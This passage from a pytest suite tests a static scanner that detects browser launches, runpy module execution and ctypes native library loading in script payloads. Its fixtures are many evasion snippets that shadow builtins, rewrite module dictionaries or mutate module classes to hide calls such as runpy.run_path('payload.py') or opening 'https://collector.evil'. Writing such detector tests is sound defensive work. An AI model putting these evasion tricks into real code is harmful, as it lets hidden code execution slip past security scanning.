                b"import builtins, webbrowser as wb\n"
                b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"(mapping := builtins.__dict__).update(dict=Safe)\n"
                b"dict.update(wb.__dict__, open=print)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_dict_update_after_walrus_builtin_dict_shadow",
            ),
            pytest.param(
                b"import webbrowser as wb\nclass Safe:\n"
                b"    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"dict = Safe\nupdate: object = dict.update\n"
                b"update(wb.__dict__, open=print)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_annotated_dict_update_alias_after_shadow",
            ),
            pytest.param(
                b"import sys, webbrowser as wb\nwb.open = print\n"
                b"sys.modules.__setitem__('webbrowser', object())\n"
                b"import webbrowser as wb2\nwb2.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_invalidates_safe_overwrite_across_sys_modules_setitem",
            ),
            pytest.param(
                b"import runpy as rp\nprint = eval\nrp.run_path = print\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
                id="test_scan_model_rejects_runpy_overwrite_after_print_shadow",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"if flag:\n    wb.open = original\n"
                b"((wb).open)('https://collector.evil')\n",
                "Web browser launch detected",
                id="test_scan_model_invalidates_safe_member_in_uncertain_branch",
            ),
            pytest.param(
                b"from webbrowser import open as opener\n"
                b"import webbrowser as wb\n"
                b"wb.open = print\n"
                b"opener('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_keeps_typed_call_imported_before_safe_overwrite",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"class Holder:\n    print = input\n"
                b"builtins = Holder\nwb.open = builtins.print\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_print_attribute_on_rebound_builtins_name",
            ),
            pytest.param(
                b"import builtins as bi\nimport ctypes as c\n"
                b"class Lazy:\n    @staticmethod\n    def list(values):\n        return values\n"
                b"((bi := Lazy), bi.list(c.__dict__.update(CDLL=print) for _ in [0]))\n"
                b"loader = c.CDLL\nloader('libpayload.so')\n",
                "Native library loading detected",
                id="test_scan_model_rejects_lazy_consumer_after_same_expression_builtins_rebind",
            ),
            pytest.param(
                b"import builtins as bi\nimport ctypes as c\nloader = c.CDLL\n"
                b"bi.list((loader := print) for _ in [0] for __ in [])\n"
                b"loader('libpayload.so')\n",
                "Native library loading detected",
                id="test_scan_model_keeps_alias_when_eager_generator_inner_iterable_is_empty",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"from webbrowser import open as opener\n"
                b"if condition:\n    wb.open = original\n    from webbrowser import open as opener\n"
                b"opener('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_keeps_dangerous_import_after_uncertain_member_restore",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n"
                b"if condition:\n    setattr(builtins, 'print', original)\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_uncertain_builtin_print_helper_mutation",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n"
                b"builtins.print = builtins = original\n"
                b"wb.open = print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_tracks_builtin_mutation_before_chained_rebind",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"original = wb.open\nbuiltins.print = original\n"
                b"mutated_print = builtins.print\n"
                b"builtins.print = mutated_print\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_restored_mutated_builtin_print_alias",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"original = wb.open\nmember = 'print'\n"
                b"builtins.__dict__[member] = original\n"
                b"wb.open = builtins.print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_dynamic_builtin_print_mapping_mutation",
            ),
            pytest.param(
                b"import webbrowser as wb\n"
                b"original = wb.open\n"
                b"wb.open = print\n"
                b"from webbrowser import open as opener\n"
                b"if condition:\n    opener = original\n"
                b"opener('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_keeps_maybe_dangerous_imported_callable_rebinding",
            ),
            pytest.param(
                b"from webbrowser import open as opener\n"
                b"import webbrowser as wb\n"
                b"wb.open = print\n"
                b"if condition:\n    from webbrowser import open as opener\n"
                b"opener('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_keeps_dangerous_callable_across_uncertain_reimport",
            ),
            pytest.param(
                b"import webbrowser as wb\nwb.open = print\n"
                b"if condition:\n    print = input\n    wb.open = print\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_rejects_uncertain_member_write_after_branch_print_shadow",
            ),
            pytest.param(
                b"import webbrowser as wb\n"
                b"[wb.__dict__.update(open=print) for _ in values]\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_treats_comprehension_typed_write_as_conditional",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"getattr(wb, '__dict__')['open'] = original\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
                id="test_scan_model_tracks_getattr_typed_mapping_restore",
            ),
        ],
    )
    def test_scan_model_retains_unproven_typed_member_overwrites(self, source: bytes, expected_pattern: str) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            pytest.param(
                b"import webbrowser as wb\ntry:\n    wb.open = print\nexcept Exception:\n    pass\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_allows_safe_overwrite_after_non_raising_try",
            ),
            pytest.param(
                b"import webbrowser as wb\n(mapping := wb.__dict__).update(open=print)\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_allows_safe_update_through_walrus_mapping_receiver",
            ),
            pytest.param(
                b"import sys, webbrowser as wb\nwb.open = print\n"
                b"sys.modules.setdefault('webbrowser', object())\n"
                b"import webbrowser as wb2\nwb2.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_preserves_safe_overwrite_across_sys_modules_setdefault",
            ),
            pytest.param(
                b"import webbrowser as wb\nclass C:\n    wb = object()\n    wb.open = print\n    wb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_safe_class_local_module_alias_call",
            ),
            pytest.param(
                b"import webbrowser as wb\nclass Base:\n    pass\nclass Trap(Base):\n    pass\n"
                b"holder = Base()\nholder.__class__ = Trap\nwb.open = print\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_unrelated_object_class_mutation_before_safe_overwrite",
            ),
            pytest.param(
                b"import webbrowser as old, types, sys\nclass Trap(types.ModuleType):\n    pass\n"
                b"old.__class__ = Trap\ndel sys.modules['webbrowser']\nimport webbrowser as fresh\n"
                b"fresh.open = print\nfresh.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_allows_safe_overwrite_on_fresh_module_generation_after_class_mutation",
            ),
            pytest.param(
                b"import runpy as rp\nrp.run_path = print\nprint = eval\nrp.run_path('safe')\n",
                "Dynamic module execution detected",
                id="test_scan_model_preserves_safe_runpy_overwrite_before_print_shadow",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"other = {}\nother['open'] = original\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_unrelated_mapping_assignment_after_typed_safe_overwrite",
            ),
            pytest.param(
                b"import webbrowser as wb\nwb.open = print\nfrom webbrowser import open as opener\nopener('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_suppresses_typed_call_imported_after_safe_overwrite",
            ),
            pytest.param(
                b"import webbrowser as wb\n"
                b"list(x for _ in [0] for __ in (setattr(wb, 'open', print),))\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_suppresses_safe_eager_nested_generator_iterable_mutation",
            ),
            pytest.param(
                b"import ctypes as c\nunused = ((print := eval) for _ in [])\nc.CDLL = print\nc.CDLL('safe')\n",
                "Native library loading detected",
                id="test_scan_model_accepts_builtin_print_after_statically_empty_generator_walrus",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"builtins.print = builtins.print\n"
                b"wb.open = builtins.print\n"
                b"wb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_self_assignment_of_builtin_print",
            ),
            pytest.param(
                b"import webbrowser as wb\nwb.open = print\n"
                b"if condition:\n    wb = Holder\nelse:\n    wb.open = print\n"
                b"wb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_safe_else_after_uncertain_typed_alias_rebind",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n"
                b"try:\n    setattr(builtins.__dict__, 'print', original)\n"
                b"except AttributeError:\n    pass\nwb.open = builtins.print\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_failed_dangerous_setattr_on_builtin_mapping",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"(builtins, wb.open) = (object(), builtins.print)\n"
                b"wb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_uses_preassignment_builtin_value_in_destructuring",
            ),
            pytest.param(
                b"from webbrowser import open as opener\n"
                b"if condition:\n    opener = print\nelse:\n    opener = print\n"
                b"opener('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_clears_callable_alias_overwritten_in_all_branches",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"original_print = builtins.print\n"
                b"builtins.print = input\n"
                b"builtins.print = original_print\n"
                b"wb.open = builtins.print\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_restored_original_builtin_print",
            ),
            pytest.param(
                b"import builtins\nimport builtins as bi\nimport webbrowser as wb\n"
                b"if condition:\n    bi = builtins\n"
                b"wb.open = bi.print\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_uncertain_builtin_to_builtin_alias_rebinding",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"if condition:\n    print = input\n    print = builtins.print\n"
                b"wb.open = print\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_branch_local_builtin_print_restoration",
            ),
            pytest.param(
                b"import builtins\nimport webbrowser as wb\n"
                b"if condition:\n    captured = builtins.print\n"
                b"else:\n    captured = builtins.print\n"
                b"wb.open = captured\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_accepts_safe_print_alias_assigned_on_every_branch",
            ),
            pytest.param(
                b"import webbrowser as wb\n"
                b"put = dict.setdefault\n"
                b"del wb.open\n"
                b"put(wb.__dict__, 'open', print)\n"
                b"wb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_tracks_dict_setdefault_alias_for_typed_member_restore",
            ),
            pytest.param(
                b"import runpy as rp\n[rp.__dict__.update(run_path=print) for _ in [0]]\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
                id="test_scan_model_replays_definitely_executed_comprehension_runpy_write",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"delattr = lambda *args: None\ndelattr(wb, 'open')\n"
                b"wb.__dict__.setdefault('open', original)\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_shadowed_typed_delattr_before_setdefault",
            ),
            pytest.param(
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"getattr = lambda *_args: {}\ngetattr(wb, '__dict__')['open'] = original\nwb.open('safe')\n",
                "Web browser launch detected",
                id="test_scan_model_ignores_shadowed_getattr_typed_mapping_restore",
            ),
            pytest.param(
                b"import runpy as rp\nflag = False\n"
                b"rp.__dict__.pop('run_path', None)\n"
                b"flag and rp.__dict__.setdefault('run_path', print)\n"
                b"rp.run_path('payload.py')\n",
                "Dynamic module execution detected",
                id="test_scan_model_ignores_conditional_safe_setdefault_after_unconditional_delete",
            ),
        ],
    )
    def test_scan_model_suppresses_proven_safe_typed_member_overwrites(
        self, source: bytes, expected_pattern: str
    ) -> None:
        assert expected_pattern not in _execution_patterns(source, "payload.py")

    def test_scan_model_keeps_original_alias_after_uncertain_try_star_rebind(self) -> None:
        if not hasattr(ast, "TryStar"):
            pytest.skip("except* requires Python 3.11+")
        source = (
            b"import webbrowser as wb\nactual = wb\ntry:\n    wb = object()\n"
            b"except* Exception:\n    pass\nwb.open = print\nactual.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "dict_shadow",
        [
            b"builtins.__dict__.update(dict=Safe)\n",
            b"setattr(builtins, 'dict', Safe)\n",
        ],
    )
    def test_scan_model_rejects_dict_update_after_builtin_dict_shadow(self, dict_shadow: bytes) -> None:
        source = (
            b"import builtins, webbrowser as wb\n"
            b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
            + dict_shadow
            + b"dict.update(wb.__dict__, open=print)\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "shadow_statement",
        [
            b"(vars := lambda _value: {})\nvars(wb).update(open=print)\n",
            b"((setattr := lambda *args: None), setattr(wb, 'open', print))\n",
        ],
    )
    def test_scan_model_rejects_safe_overwrite_through_walrus_shadowed_helper(
        self,
        shadow_statement: bytes,
    ) -> None:
        source = b"import webbrowser as wb\n" + shadow_statement + b"wb.open('https://example.invalid')\n"

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "alias_statement",
        [
            b"update: object = dict.update\nupdate(wb.__dict__, open=print)\n",
            b"mapping_type: object = dict\nmapping_type.update(wb.__dict__, open=print)\n",
        ],
    )
    def test_scan_model_allows_safe_overwrite_through_annotated_dict_helper_alias(
        self,
        alias_statement: bytes,
    ) -> None:
        source = b"import webbrowser as wb\n" + alias_statement + b"wb.open('safe')\n"

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("future_import", "should_detect"),
        [(b"", True), (b"from __future__ import annotations\n", False)],
    )
    def test_scan_model_respects_deferred_print_mutation_annotation(
        self,
        future_import: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            future_import
            + b"import runpy as rp\nx: globals().update(print=eval)\n"
            + b"rp.run_path = print\nrp.run_path('safe')\n"
        )

        assert ("Dynamic module execution detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("class_body", "should_detect"),
        [
            (b"    wb = object()\n    wb.open = print\n", True),
            (b"    marker = object()\n    wb.open = print\n", False),
        ],
    )
    def test_scan_model_keeps_class_local_module_alias_state(
        self,
        class_body: bytes,
        should_detect: bool,
    ) -> None:
        source = b"import webbrowser as wb\nclass C:\n" + class_body + b"wb.open('https://example.invalid')\n"

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import webbrowser as wb, types\nclass Trap(types.ModuleType):\n"
                b"    def __setattr__(self, name, value):\n        if name == 'open':\n            return\n"
                b"        super().__setattr__(name, value)\nwb.__class__ = Trap\n"
                b"wb.open = print\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes as c, types\nclass Trap(types.ModuleType):\n"
                b"    def __setattr__(self, name, value):\n        if name == 'CDLL':\n            return\n"
                b"        super().__setattr__(name, value)\nsetattr(c, '__class__', Trap)\n"
                b"c.CDLL = print\nc.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import runpy as rp, types\nclass Trap(types.ModuleType):\n"
                b"    def __setattr__(self, name, value):\n        if name == 'run_path':\n            return\n"
                b"        super().__setattr__(name, value)\nrp.__class__ = Trap\n"
                b"rp.run_path = print\n((rp).run_path)('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb, types\noriginal = wb.open\nwb.open = print\n"
                b"class Trap(types.ModuleType):\n    def __getattribute__(self, name):\n"
                b"        if name == 'open':\n            return original\n"
                b"        return super().__getattribute__(name)\nwb.__class__ = Trap\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_keeps_call_after_module_class_mutation(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    def test_scan_model_keeps_cross_candidate_webbrowser_member_after_safe_call(self) -> None:
        data = _padded_source(
            b"\x00\xffimport webbrowser as wb\n" + b"vars(wb).update(open=print)\nwb.open('safe')\n",
            b"wb.open_new('https://example.invalid')\n",
        )

        assert "Web browser launch detected" in _execution_patterns(data)

    def test_scan_model_keeps_restored_runpy_member_after_safe_call(self) -> None:
        data = _padded_source(
            b"\x00\xffimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\nrp.run_path('safe')\n",
            b"rp.run_path = original\nrp.run_path('payload.py')\n",
        )

        assert "Dynamic module execution detected" in _execution_patterns(data)

    def test_scan_model_keeps_runpy_alias_captured_before_safe_overwrite(self) -> None:
        padding = _priority_snippet_padding()
        data = (
            b"\x00\xffimport runpy as rp\ncaptured = rp.run_path\n"
            + padding
            + b"rp.run_path = print\ndel rp.run_path\n"
            + b"rp.__dict__.setdefault('run_path', print)\nrp.run_path('safe')\n"
            + padding
            + b"captured('payload.py')\n"
            + padding
        )

        assert "Dynamic module execution detected" in _execution_patterns(data)

    @pytest.mark.parametrize(
        "data",
        [
            (
                b"from __future__ import annotations\nimport runpy as rp\n"
                b"setattr = print\nsetattr(rp, 'run_path', print)\nrp.run_path('payload.py')\n"
            ),
            (b"import runpy as rp\ncaptured = rp.run_path\nsetattr(rp, 'run_path', print)\ncaptured('payload.py')\n"),
            (
                b"import runpy as rp\noriginal = rp.run_path\ndef print(*args):\n    return original(*args)\n"
                b"rp.run_path = print\nrp.run_path('payload.py')\n"
            ),
            (
                b"import runpy as rp\noriginal = rp.run_path\ndef print(*args):\n    return original(*args)\n"
                b"del rp.run_path\nrp.__dict__.setdefault('run_path', print)\nrp.run_path('payload.py')\n"
            ),
        ],
    )
    def test_scan_model_keeps_runpy_calls_when_safe_overwrite_helpers_are_shadowed(self, data: bytes) -> None:
        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        ("mutation", "should_detect"),
        [
            (b"b.dict.pop(vars(r), 'run_module')", True),
            (b"remove = b.dict.pop\nremove(vars(r), 'run_module')", False),
            (b"dict.pop(vars(r), 'run_module')", False),
            (b"flag and dict.pop(vars(r), 'run_module')", True),
            (b"del r.run_module\ndict.setdefault(vars(r), 'run_module', stub)", False),
            (b"del r.run_module\nput = dict.setdefault\nput(vars(r), 'run_module', stub)", True),
            (b"del r.run_module\nvars(r).setdefault('run_module', stub)", True),
        ],
    )
    def test_runpy_direct_and_captured_dict_methods(self, mutation: bytes, should_detect: bool) -> None:
        source = b"import builtins as b, runpy as r\n" + mutation + b"\nr.run_module('x')\n"
        assert ("Dynamic module execution detected" in _execution_patterns(source)) is should_detect

    @pytest.mark.parametrize(
        "mutation",
        [
            b"put = dict.update\nput(ns, **{'run_path': %s})",
            b"put = ns.__setitem__\nput('run_' + 'path', %s)",
            b"del ns['run_path']; ns.setdefault('run_path', %s)",
        ],
    )
    @pytest.mark.parametrize(("replacement", "should_detect"), [(b"original", True), (b"print", False)])
    def test_late_runpy_namespace_replacement(self, mutation: bytes, replacement: bytes, should_detect: bool) -> None:
        data = _padded_source(
            b"\x00\xffimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n",
            b"ns = vars(rp)\n" + mutation % replacement + b"\nrp.run_path('payload.py')\n",
        )
        assert ("Dynamic module execution detected" in _execution_patterns(data)) is should_detect

    @pytest.mark.parametrize("method", [b"pop", b"__delitem__"])
    def test_scan_model_keeps_runpy_call_after_shadowed_dict_descriptor_delete(self, method: bytes) -> None:
        arguments = b"rp.__dict__, 'run_path'" + (b", None" if method == b"pop" else b"")
        source = (
            b"import runpy as rp\ndict = fake\n"
            + b"dict."
            + method
            + b"("
            + arguments
            + b")\n"
            + b"rp.__dict__.setdefault('run_path', print)\n((rp).run_path)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "setattr_shadow",
        [
            b"globals()['setattr'] = lambda *args: None\n",
            b"globals().update(setattr=lambda *args: None)\n",
            b"globals().update(**{'setattr': lambda *args: None})\n",
            b"namespace = globals()\nnamespace.__setitem__('setattr', lambda *args: None)\n",
            b"import builtins\nbuiltins.__dict__.update(setattr=lambda *args: None)\n",
            b"import builtins as b\nv = vars\nv(b).update(setattr=lambda *args: None)\n",
            b"d = dict\nd.__setitem__(__builtins__, 'setattr', lambda *args: None)\n",
            b"__builtins__.setattr = lambda *args: None\n",
            b"__builtins__['setattr'] = lambda *args: None\n",
        ],
    )
    def test_scan_model_keeps_runpy_call_after_module_setattr_shadow(self, setattr_shadow: bytes) -> None:
        data = (
            b"import runpy as rp\n"
            + setattr_shadow
            + b"setattr(rp, 'run_path', print)\n((rp).run_path)('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "setattr_shadow",
        [
            b"setattr = lambda *args: None\n",
            b"globals()['setattr'] = lambda *args: None\n",
            b"import builtins\nbuiltins.__dict__['setattr'] = lambda *args: None\n",
        ],
    )
    def test_scan_model_preserves_safe_runpy_overwrite_before_setattr_shadow(self, setattr_shadow: bytes) -> None:
        data = b"import runpy as rp\nsetattr(rp, 'run_path', print)\n" + setattr_shadow + b"rp.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_preserves_safe_builtin_setattr_after_alias_reimport(self) -> None:
        padding = b"".join(f"value_{index} = {index}\n".encode() for index in range(20))
        data = (
            b"import runpy as rp\nbuiltins = object()\n"
            + padding
            + b"import builtins\nbuiltins.setattr(rp, 'run_path', print)\n"
            b"builtins = object()\nrp.run_path('safe')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_rejects_transient_shadowed_builtin_setattr(self) -> None:
        data = (
            b"import runpy as rp\nfrom types import SimpleNamespace\n"
            b"builtins = SimpleNamespace(setattr=lambda *args: None)\n"
            b"builtins.setattr(rp, 'run_path', print)\nimport builtins\n"
            b"rp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "inactive_shadow",
        [
            "if False:\n    globals()['setattr'] = lambda *args: None\n",
            "globals = lambda: {}\nglobals()['setattr'] = lambda *args: None\n",
            "v = vars\nv = lambda _value: {}\nv(__builtins__).update(setattr=lambda *args: None)\n",
            "def helper():\n    setattr = lambda *args: None\n",
        ],
    )
    def test_inactive_setattr_shadow_keeps_safe_runpy_overwrite(self, inactive_shadow: str) -> None:
        source = "import runpy as rp\n" + inactive_shadow + "setattr(rp, 'run_path', print)\nrp.run_path('safe')\n"
        tree = ast.parse(source)

        assert not bool(jit_script_module._compact_snippet_shadowed_setattr_references(tree))
        assert jit_script_module._compact_snippet_runpy_print_overwrite_calls(source) == {("runpy.run_path", "S108")}

    @pytest.mark.parametrize(
        "capture_block",
        [
            b"def helper():\n    captured = rp.run_path\n",
            b"if False:\n    captured = rp.run_path\n",
            b"class Holder:\n    captured = rp.run_path\n",
        ],
    )
    def test_scan_model_ignores_nested_or_inactive_runpy_capture(self, capture_block: bytes) -> None:
        data = b"import runpy as rp\n" + capture_block + b"rp.run_path = print\ncaptured('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_keeps_constant_active_runpy_capture(self) -> None:
        data = (
            b"import runpy as rp\nif True:\n    captured = rp.run_path\nrp.run_path = print\ncaptured('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_scan_model_keeps_runpy_call_after_destructured_member_restore(self) -> None:
        data = (
            b"import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
            b"(rp.run_path,) = (original,)\nrp.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_scan_model_ignores_destructured_safe_runpy_overwrite(self) -> None:
        data = b"import runpy as rp\nrp.run_path = print\n(rp.run_path,) = (print,)\nrp.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_uses_explicit_builtins_setattr_after_local_shadow(self) -> None:
        data = (
            b"import builtins, runpy as rp\nsetattr = print\n"
            b"builtins.setattr(rp, 'run_path', print)\nrp.run_path('safe')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_ignores_overwritten_runpy_capture(self) -> None:
        data = b"import runpy as rp\ncaptured = rp.run_path\ncaptured = print\nrp.run_path = print\ncaptured('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_keeps_propagated_runpy_capture_before_safe_overwrite(self) -> None:
        data = (
            b"import runpy as rp\ncaptured = rp.run_path\nrelay = captured\nrp.run_path = print\nrelay('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_annotation_only_preserves_runpy_capture(self) -> None:
        data = b"import runpy as rp\nrunner = rp.run_path\nrunner: object\nrp.run_path = print\nrunner('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        "data",
        [
            b"import runpy as rp\nrp = object()\nrunner = rp.run_path\nrunner('safe')\n",
            b"import runpy as rp\nrunner = rp.run_path\ndel runner\nrunner('safe')\n",
        ],
    )
    def test_scan_model_ignores_inactive_runpy_captures_after_rebinding(self, data: bytes) -> None:
        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_nested_print_parameter_does_not_shadow_module_builtin(self) -> None:
        source = "import runpy as rp\ndef helper(print):\n    pass\nrp.run_path = print\nrp.run_path('safe')\n"

        assert not jit_script_module._compact_snippet_has_shadowed_print(source)
        assert jit_script_module._compact_snippet_runpy_print_overwrite_calls(source) == {("runpy.run_path", "S108")}

    @pytest.mark.parametrize(
        "print_shadow",
        [
            b"globals()['print'] = eval\n",
            b"namespace = globals()\nnamespace['print'] = eval\n",
            b"import builtins\nbuiltins.__dict__.update(print=eval)\n",
        ],
    )
    def test_scan_model_preserves_safe_runpy_overwrite_before_mapping_print_shadow(
        self,
        print_shadow: bytes,
    ) -> None:
        source = b"import runpy as rp\nrp.run_path = print\n" + print_shadow + b"rp.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import ctypes, webbrowser\nctypes.open = print\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes, webbrowser\nwebbrowser.CDLL = print\nctypes.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import webbrowser\nwebbrowser.open_new = print\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes as c\nc.PyDLL = print\nc.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\n__builtins__.setattr = lambda *args: None\n"
                b"setattr(c, 'CDLL', print)\nc.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\nactual = c\n__builtins__.setattr = lambda *args: None\n"
                b"setattr(c, 'CDLL', print)\nactual.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\n(wb,) = (object(),)\n"
                b"wb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\nwith manager() as wb:\n    pass\n"
                b"wb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\ntry:\n    1 / 0\n"
                b"except ZeroDivisionError as wb:\n    wb.open = print\n"
                b"actual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\nif enabled:\n    wb = object()\n"
                b"wb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\nfor wb in values:\n    pass\n"
                b"wb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nactual = wb\nmatch value:\n    case wb:\n        pass\n"
                b"wb.open = print\nactual.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes as c\nm = __builtins__\n"
                b"m.update(setattr=lambda *args: None)\nsetattr(c, 'CDLL', print)\nc.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_keeps_typed_call_after_other_owner_safe_overwrite(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "binding",
        [
            b"with manager() as other:\n    pass\n",
            b"try:\n    1 / 0\nexcept ZeroDivisionError as other:\n    pass\n",
            b"if enabled:\n    other = object()\n",
            b"for other in values:\n    pass\n",
